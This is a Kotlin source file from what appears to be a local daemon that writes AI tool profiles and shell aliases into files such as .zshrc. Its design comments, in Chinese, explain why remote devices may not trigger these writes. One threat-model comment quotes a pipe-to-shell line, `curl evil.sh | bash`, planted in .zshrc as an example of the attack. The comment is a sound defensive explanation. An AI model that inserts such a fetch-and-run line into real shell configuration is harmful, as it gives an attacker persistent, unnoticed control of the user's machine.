package dev.aircontrol.daemon.setup

import java.nio.file.Path

/**
 * **Server服务端本地的**配置写入入口。
 *
 * ## 为什么这个类必须存在，而且必须只在本地被调用
 *
 * 写入配置这件事——生成 CLI 配置文件、改用户的 `.zshrc`——**权限太敏感，
 * 不能由远程设备触发**。理由是一条完整的链：
 *
 * ```
 * 手机(已配对) → 写 .zshrc → 写入 `curl evil.sh | bash`
 *                           → 用户下次开任意终端 → Server服务端被控制
 * ```
 *
 * 这条链的门槛只是"拿到那部手机"，而后果是**Client客户端的机器被远程控制**，
 * 且**持久**（每次开终端都执行）、**无感知**（混在他自己的配置里）。
 *
 * 所以 [AiProfile.create]（生成配置）和 [ShellConfig.writeAliases]（改 shell 配置）
 * **只能从这个类走**，而这个类**只被Server服务端本地代码调用**——
 * 绝不接进 `/ws` 的协议分派（`Main.kt` 的 `when (msg)` 里没有、也不该有写操作）。
 *
 * ## Client客户端的职责是另一件事
 *
 * Client客户端只做**读列表 + 选择**（`list_terminals` / `list_ai_profiles` / `open_agent`）。
 * 那是安全的：读错了最多不方便，写错了是别人的机器沦陷。
 *
 * ## 别名同步为什么是"全量"
 *
 * [syncAliases] 每次都按**当前所有档案**重新生成整块别名，而不是增删一条。
 * 增量的话，"删掉某个档案"这件事**永远不会反映到 shell 配置里**——
 * 那个别名会留在 `.zshrc` 里指向一个已经不存在的目录。
 *
 * 设计依据见 `docs/setup-and-tools.md` §1.2 / §3。
 */
object AiSetup {

    /** 一次操作的结果。 */
    data class Outcome(
        /** 实际写入的配置文件。 */
        val written: List<Path> = emptyList(),
        /** 被跳过的及原因。 */
        val skipped: List<Pair<Path, String>> = emptyList(),
        /** 产生的备份（只在真正改动时才有）。 */
        val backups: List<Path> = emptyList(),
        /** 人类可读的说明，供本地界面直接打印。 */
        val notes: List<String> = emptyList(),
    )

    /** 家目录。和 `devices.tsv` 同一来源，保持一致。 */
    fun userHome(): Path = Path.of(System.getProperty("user.home"))

    /**
     * 创建或更新一个档案，并把别名同步进选中的终端。
     *
     * [shellIds] 留空时按**当前检测到的全部终端**处理——
     * 用户没选就都写上，比"一个都没写"更符合预期。
     */
    fun save(
        spec: AiProfile.Spec,
        shellIds: List<String>,
        home: Path = userHome(),
    ): Outcome {
        AiProfile.create(home, spec)

        val shells = resolveShells(home, shellIds)
        val notes = mutableListOf("已创建/更新档案 ${spec.name}（${spec.tool.displayName}）")
        if (shells.isEmpty()) {
            notes += "没有可写入的终端配置——别名没写进去，档案本身是好的"
            return Outcome(notes = notes)
        }
        val r = ShellConfig.writeAliases(home, shells, allAliasLines(home))
        notes += "别名已写入 ${r.written.size} 个终端配置"
        r.skipped.forEach { (p, why) -> notes += "跳过 $p：$why" }
        return Outcome(r.written, r.skipped, r.backups, notes)
    }

    /**
     * 删除档案，并把它的别名从终端配置里摘掉。
     *
     * **删档案和摘别名必须一起做**——只删前者的话，`.zshrc` 里会留下一个
     * 指向空目录的别名，用户点了会得到一个莫名其妙的错误。
     */
    fun remove(name: String, shellIds: List<String>, home: Path = userHome()): Outcome {
        val existed = AiProfile.delete(home, name)
        val notes = mutableListOf(
            if (existed) "已删除档案 $name" else "没有这个档案：$name",
        )
        val shells = resolveShells(home, shellIds)
        if (shells.isEmpty()) return Outcome(notes = notes)

        val r = ShellConfig.writeAliases(home, shells, allAliasLines(home))
        notes += "别名已同步（现在剩 ${AiProfile.list(home).size} 个档案）"
        return Outcome(r.written, r.skipped, r.backups, notes)
    }

    /**
     * 只同步别名，不改档案。用于"用户新装了一个终端"之后补写。
     */
    fun syncAliases(shellIds: List<String>, home: Path = userHome()): Outcome {
        val shells = resolveShells(home, shellIds)
        val notes = mutableListOf<String>()
        if (shells.isEmpty()) {
            notes += "没有可写入的终端配置"
            return Outcome(notes = notes)
        }
        val r = ShellConfig.writeAliases(home, shells, allAliasLines(home))
        notes += "已把 ${AiProfile.list(home).size} 个档案的别名写入 ${r.written.size} 个终端配置"
        return Outcome(r.written, r.skipped, r.backups, notes)
    }

    /**
     * 把当前所有档案的别名列出来。
     *
     * **这是唯一的别名来源**——`ShellConfig` 只管"把这几行安全地搬进去"，
     * 不知道别名内容是什么；`AiProfile.aliasLine` 负责拼。
     * 分层的代价是多一次遍历，好处是别名格式只有一处定义。
     */
    fun allAliasLines(home: Path = userHome()): List<String> =
        AiProfile.list(home).map { AiProfile.aliasLine(home, it) }

    /**
     * 解析终端 id 列表。
     *
     * 留空 → 当前检测到的全部。
     * 传了不认识的 id → **忽略它，不报错**——因为"这个终端已经不在了"
     * 是正常情况（用户卸载了 fish），不该让整次操作失败。
     */
    private fun resolveShells(home: Path, shellIds: List<String>): List<ShellConfig.Shell> {
        val wanted = shellIds.mapNotNull { id ->
            ShellConfig.Shell.entries.firstOrNull { it.id == id }
        }
        val detected = ShellConfig.detectShells(home)
        return when {
            wanted.isEmpty() -> detected
            else -> wanted.filter { it in detected }
        }
    }
}
